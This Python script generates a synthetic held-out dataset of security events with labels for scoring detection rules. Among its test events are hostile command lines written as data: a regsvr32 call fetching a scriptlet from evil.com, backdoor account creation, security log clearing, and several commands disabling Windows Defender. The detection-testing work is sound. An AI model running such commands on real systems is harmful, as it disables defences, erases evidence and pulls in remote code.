#!/usr/bin/env python3
"""Generate held-out evaluation dataset (data/p6_heldout/).

Uses seed 999, different hosts/users/timing from all other datasets
(seed 42 generated set, extended p5_2_dev set, 54-event independent set).
Never consulted during rule changes; scoring happens only at the end.

Produces:
  data/p6_heldout/events.jsonl          - all held-out events
  data/p6_heldout/ground_truth.json     - per-event classification labels
  data/p6_heldout/README.md             - seed, size, composition, hashes
"""

from __future__ import annotations

import hashlib
import json
import random
from datetime import UTC, datetime, timedelta
from pathlib import Path

SEED = 999
random.seed(SEED)

OUT_DIR = Path(__file__).resolve().parents[1] / "data" / "p6_heldout"
OUT_DIR.mkdir(parents=True, exist_ok=True)

BASE = datetime(2025, 6, 3, 6, 0, 0, tzinfo=UTC)

HOSTS = [
    "WKSTN-70", "WKSTN-71", "WKSTN-72", "WKSTN-73",
    "SRV-60", "SRV-61", "DC-60", "LAPTOP-60",
]
USERS = [
    "heldout-zoe", "heldout-yan", "heldout-xavi", "heldout-will",
    "heldout-uma", "heldout-tina", "heldout-sam",
]

events: list[dict] = []
ground_truth: list[dict] = []

event_counter = 0


def add_event(
    event_type: str,
    host: str,
    offset_seconds: int,
    user: str | None = None,
    process: dict | None = None,
    network: dict | None = None,
    authentication: dict | None = None,
    classification: str | None = None,
    expected_categories: list[str] | None = None,
) -> None:
    global event_counter
    event_counter += 1
    ts = BASE + timedelta(seconds=offset_seconds)
    raw: dict = {
        "event_id": f"heldout-{event_counter:06d}",
        "timestamp": ts.strftime("%Y-%m-%dT%H:%M:%SZ"),
        "event_type": event_type,
        "host": host,
        "user": user,
        "source": "jsonl",
    }
    if process is not None:
        raw["process"] = process
    if network is not None:
        raw["network"] = network
    if authentication is not None:
        raw["authentication"] = authentication
    events.append(raw)
    ground_truth.append(
        {
            "event_id": raw["event_id"],
            "classification": classification or "unlabeled",
            "scenario_id": None,
            "expected_detection_categories": expected_categories or [],
            "expected_severity": None,
            "explanation": "Held-out evaluation event; ground truth unknown at rule-change time.",
            "event_type": event_type,
        }
    )


# ── 1. Failed login bursts with irregular spacing and several bursts per user ──
# Burst A: 6 failures from same source, irregular spacing (should detect)
times_a = [0, 17, 43, 71, 103, 139]  # irregular gaps
for i, off in enumerate(times_a):
    add_event(
        "auth.login.failure",
        "WKSTN-70",
        off,
        user="heldout-zoe",
        process={
            "name": "sshd",
            "path": "/usr/sbin/sshd",
            "pid": 1000 + i,
            "command_line": "/usr/sbin/sshd",
            "user": "heldout-zoe",
        },
        authentication={
            "outcome": "failure",
            "username": "heldout-zoe",
            "source_address": "198.51.100.70",
        },
        classification="suspicious",
        expected_categories=["failed_login_burst"],
    )

# Burst B: 7 failures from different source, bursts at t=200 and t=500 (two bursts same user)
for i, off in enumerate([200, 220, 240, 500, 520, 540, 560]):
    add_event(
        "auth.login.failure",
        "WKSTN-71",
        off,
        user="heldout-yan",
        process={
            "name": "sshd",
            "path": "/usr/sbin/sshd",
            "pid": 2000 + i,
            "command_line": "/usr/sbin/sshd",
            "user": "heldout-yan",
        },
        authentication={
            "outcome": "failure",
            "username": "heldout-yan",
            "source_address": "198.51.100.71",
        },
        classification="suspicious",
        expected_categories=["failed_login_burst"],
    )

# Burst C: only 4 failures (below threshold of 5 - should NOT alert)
for i, off in enumerate([800, 815, 830, 845]):
    add_event(
        "auth.login.failure",
        "WKSTN-72",
        off,
        user="heldout-xavi",
        process={
            "name": "sshd",
            "path": "/usr/sbin/sshd",
            "pid": 3000 + i,
            "command_line": "/usr/sbin/sshd",
            "user": "heldout-xavi",
        },
        authentication={
            "outcome": "failure",
            "username": "heldout-xavi",
            "source_address": "198.51.100.72",
        },
        classification="benign",
    )


# ── 2. C2 beacons on different ports with different jitter ──
# Beacon A: 7 connections, port 4433, regular 30s interval (suspicious - non-standard port)
for i in range(7):
    add_event(
        "network.connect",
        "WKSTN-73",
        1200 + i * 30,
        user="heldout-will",
        process={
            "name": "svchost.exe",
            "path": "C:\\Windows\\System32\\svchost.exe",
            "pid": 4000 + i,
            "command_line": "svchost.exe -k netsvcs",
            "user": "heldout-will",
        },
        network={
            "direction": "outbound",
            "remote_address": "203.0.113.70",
            "remote_port": 4433,
            "local_port": 50001,
            "protocol": "tcp",
        },
        classification="suspicious",
        expected_categories=["c2_beacon"],
    )

# Beacon B: 6 connections, port 8080, regular 45s interval (suspicious - non-standard port for tcp)
for i in range(6):
    add_event(
        "network.connect",
        "SRV-60",
        1500 + i * 45,
        user="heldout-uma",
        process={
            "name": "powershell.exe",
            "path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "pid": 5000 + i,
            "command_line": "powershell.exe -EncodedCommand ...",
            "user": "heldout-uma",
        },
        network={
            "direction": "outbound",
            "remote_address": "198.51.100.73",
            "remote_port": 8080,
            "local_port": 50002,
            "protocol": "tcp",
        },
        classification="suspicious",
        expected_categories=["c2_beacon"],
    )

# Beacon C: 6 connections, port 443 (standard), svchost.exe, jitter 28-32s (suspicious - standard port but jittered)
for i in range(6):
    add_event(
        "network.connect",
        "SRV-61",
        1800 + i * 30 + random.choice([-2, -1, 0, 1, 2]),
        user="heldout-tina",
        process={
            "name": "svchost.exe",
            "path": "C:\\Windows\\System32\\svchost.exe",
            "pid": 6000 + i,
            "command_line": "svchost.exe -k netsvcs",
            "user": "heldout-tina",
        },
        network={
            "direction": "outbound",
            "remote_address": "203.0.113.71",
            "remote_port": 443,
            "local_port": 50003,
            "protocol": "tcp",
        },
        classification="suspicious",
        expected_categories=["c2_beacon"],
    )


# ── 3. Benign traffic ──
# Software updates on standard port 443 (benign)
for i in range(6):
    add_event(
        "network.connect",
        "LAPTOP-60",
        2100 + i * 1800,
        user="heldout-sam",
        process={
            "name": "svchost.exe",
            "path": "C:\\Windows\\System32\\svchost.exe",
            "pid": 7000 + i,
            "command_line": "svchost.exe -k netsvcs",
            "user": "heldout-sam",
        },
        network={
            "direction": "outbound",
            "remote_address": "40.70.12.100",
            "remote_port": 443,
            "local_port": 51001,
            "protocol": "https",
        },
        classification="benign",
    )

# EDR heartbeats on standard port 443 (benign)
for i in range(6):
    add_event(
        "network.connect",
        "DC-60",
        2200 + i * 3600,
        user=None,
        process={
            "name": "EDRAgent.exe",
            "path": "C:\\Program Files\\EDR\\EDRAgent.exe",
            "pid": 8000 + i,
            "command_line": "EDRAgent.exe --heartbeat",
            "user": None,
        },
        network={
            "direction": "outbound",
            "remote_address": "52.160.100.200",
            "remote_port": 443,
            "local_port": 51002,
            "protocol": "https",
        },
        classification="benign",
    )

# Admin browsing - irregular timing, DNS hostnames (benign)
admin_times = [0, 400, 1100, 3000, 7200, 15000]
for i, off in enumerate(admin_times):
    add_event(
        "network.connect",
        "LAPTOP-60",
        off,
        user="heldout-zoe",
        process={
            "name": "chrome.exe",
            "path": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
            "pid": 9000 + i,
            "command_line": "chrome.exe https://example.com",
            "user": "heldout-zoe",
        },
        network={
            "direction": "outbound",
            "remote_address": "example.com",
            "remote_port": 443,
            "local_port": 51004,
            "protocol": "https",
        },
        classification="benign",
    )

# ── 4. Extended-eval command patterns ──
# schtasks /query (benign read-only - should NOT detect)
add_event(
    "process.create",
    "SRV-60",
    2500,
    user="heldout-yan",
    process={
        "name": "schtasks.exe",
        "path": "C:\\Windows\\System32\\schtasks.exe",
        "pid": 10000,
        "command_line": 'schtasks /query /tn "SystemUpdate"',
        "user": "heldout-yan",
    },
    classification="benign",
)

# net user /add (suspicious - should detect)
add_event(
    "process.create",
    "SRV-61",
    2600,
    user="heldout-uma",
    process={
        "name": "net.exe",
        "path": "C:\\Windows\\System32\\net.exe",
        "pid": 10001,
        "command_line": "net user attacker Password123 /add",
        "user": "heldout-uma",
    },
    classification="suspicious",
    expected_categories=["local_account_creation"],
)

# wevtutil cl Security (suspicious - should detect)
add_event(
    "process.create",
    "SRV-60",
    2700,
    user="heldout-tina",
    process={
        "name": "wevtutil.exe",
        "path": "C:\\Windows\\System32\\wevtutil.exe",
        "pid": 10002,
        "command_line": "wevtutil cl Security",
        "user": "heldout-tina",
    },
    classification="suspicious",
    expected_categories=["event_log_clearing"],
)

# mshta.exe without arguments (benign - should NOT detect)
add_event(
    "process.create",
    "SRV-61",
    2800,
    user="heldout-will",
    process={
        "name": "mshta.exe",
        "path": "C:\\Windows\\System32\\mshta.exe",
        "pid": 10003,
        "command_line": "mshta.exe",
        "user": "heldout-will",
    },
    classification="benign",
)

# powershell Set-MpPreference disable (suspicious - should detect)
add_event(
    "process.create",
    "DC-60",
    2900,
    user="heldout-sam",
    process={
        "name": "powershell.exe",
        "path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "pid": 10004,
        "command_line": 'powershell.exe -ExecutionPolicy Bypass -Command "Set-MpPreference -DisableRealtimeMonitoring $true"',
        "user": "heldout-sam",
    },
    classification="suspicious",
    expected_categories=["disable_defender"],
)

# schtasks /create with SYSTEM and temp payload (suspicious - should detect)
add_event(
    "process.create",
    "WKSTN-70",
    3000,
    user="heldout-zoe",
    process={
        "name": "schtasks.exe",
        "path": "C:\\Windows\\System32\\schtasks.exe",
        "pid": 10005,
        "command_line": 'schtasks.exe /create /tn "SystemUpdate" /tr "C:\\temp\\payload.exe" /sc daily /st 09:00 /ru SYSTEM',
        "user": "heldout-zoe",
    },
    classification="suspicious",
    expected_categories=["scheduled_task"],
)

# rundll32 from temp path (suspicious - NEW pattern not in extended set)
add_event(
    "process.create",
    "WKSTN-71",
    3100,
    user="heldout-yan",
    process={
        "name": "rundll32.exe",
        "path": "C:\\Windows\\System32\\rundll32.exe",
        "pid": 10006,
        "command_line": "rundll32.exe C:\\temp\\payload.dll,EntryPoint",
        "user": "heldout-yan",
    },
    classification="suspicious",
    expected_categories=["lolbin_proxy_execution"],
)

# regsvr32 remote scriptlet (suspicious - NEW pattern not in extended set)
add_event(
    "process.create",
    "WKSTN-72",
    3200,
    user="heldout-xavi",
    process={
        "name": "regsvr32.exe",
        "path": "C:\\Windows\\System32\\regsvr32.exe",
        "pid": 10007,
        "command_line": 'regsvr32.exe /s /n /u /i:http://evil.com/sct.sct scrobj.dll',
        "user": "heldout-xavi",
    },
    classification="suspicious",
    expected_categories=["lolbin_proxy_execution"],
)

# dism.exe disable feature (suspicious - NEW pattern not in extended set)
add_event(
    "process.create",
    "WKSTN-73",
    3300,
    user="heldout-will",
    process={
        "name": "dism.exe",
        "path": "C:\\Windows\\System32\\DISM\\dism.exe",
        "pid": 10008,
        "command_line": "dism.exe /online /disable-feature /featurename:Windows-Defender",
        "user": "heldout-will",
    },
    classification="suspicious",
    expected_categories=["disable_defender"],
)

# sc stop WinDefend (suspicious - NEW pattern not in extended set)
add_event(
    "process.create",
    "SRV-60",
    3400,
    user="heldout-uma",
    process={
        "name": "sc.exe",
        "path": "C:\\Windows\\System32\\sc.exe",
        "pid": 10009,
        "command_line": "sc stop WinDefend",
        "user": "heldout-uma",
    },
    classification="suspicious",
    expected_categories=["disable_defender"],
)

# Fill remaining with unlabeled events
for i in range(40):
    add_event(
        "process.terminate",
        random.choice(HOSTS),
        4000 + i * 45,
        user=random.choice(USERS + [None]),
        process={
            "name": random.choice(["notepad.exe", "calc.exe", "explorer.exe"]),
            "path": f"C:\\Windows\\System32\\{random.choice(['notepad.exe', 'calc.exe', 'explorer.exe'])}",
            "pid": 11000 + i,
            "command_line": f"{random.choice(['notepad.exe', 'calc.exe', 'explorer.exe'])} -legit",
            "user": random.choice(USERS + [None]),
        },
        classification="unlabeled",
    )

# Write events.jsonl
with open(OUT_DIR / "events.jsonl", "w") as fh:
    for ev in events:
        fh.write(json.dumps(ev) + "\n")

# Write ground_truth.json
suspicious_count = sum(1 for g in ground_truth if g["classification"] == "suspicious")
benign_count = sum(1 for g in ground_truth if g["classification"] == "benign")
unlabeled_count = sum(1 for g in ground_truth if g["classification"] == "unlabeled")

gt_doc = {
    "dataset_id": "p6_heldout",
    "seed": SEED,
    "description": "Held-out evaluation dataset for detection accuracy work (seed 999, different hosts/users/timing from all other datasets)",
    "total_events": len(events),
    "classification_counts": {
        "suspicious": suspicious_count,
        "benign": benign_count,
        "unlabeled": unlabeled_count,
    },
    "entries": ground_truth,
}
with open(OUT_DIR / "ground_truth.json", "w") as fh:
    json.dump(gt_doc, fh, indent=2)

# Compute file hashes
events_hash = hashlib.sha256(
    (OUT_DIR / "events.jsonl").read_bytes()
).hexdigest()
gt_hash = hashlib.sha256(
    (OUT_DIR / "ground_truth.json").read_bytes()
).hexdigest()

# Write README
readme = f"""# Held-out Evaluation Dataset (p6_heldout)

## Seed: {SEED}

This dataset is used ONLY for scoring detection rule changes. It is NOT
consulted while making rule changes, to avoid tuning against the score.

## Composition

- Total events: {len(events)}
- Suspicious: {suspicious_count}
- Benign: {benign_count}
- Unlabeled: {unlabeled_count}

## Hosts (different from all other datasets)

{', '.join(sorted(HOSTS))}

## Users (different from all other datasets)

{', '.join(sorted(USERS))}

## Time base

{BASE.isoformat()}

## File hashes

- events.jsonl: {events_hash}
- ground_truth.json: {gt_hash}

## Scenarios

1. Failed login bursts: 3 groups (6 failures irregular, 7 failures two bursts, 4 failures below threshold)
2. C2 beacons: 3 beacons (port 4433 regular, port 8080 regular, port 443 jittered)
3. Benign traffic: software updates, EDR heartbeats, admin browsing
4. Extended-eval patterns: schtasks /query, net user /add, wevtutil cl,
   mshta.exe (no args), Set-MpPreference disable, schtasks /create SYSTEM
5. NEW patterns not in extended set: rundll32 from temp path, regsvr32 remote
   scriptlet, dism.exe disable feature, sc stop WinDefend
"""

with open(OUT_DIR / "README.md", "w") as fh:
    fh.write(readme)

print(f"Held-out dataset created in {OUT_DIR}")
print(f"  Events: {len(events)} (suspicious={suspicious_count}, benign={benign_count}, unlabeled={unlabeled_count})")
print(f"  Seed: {SEED}")
print(f"  events.jsonl SHA-256: {events_hash}")
print(f"  ground_truth.json SHA-256: {gt_hash}")
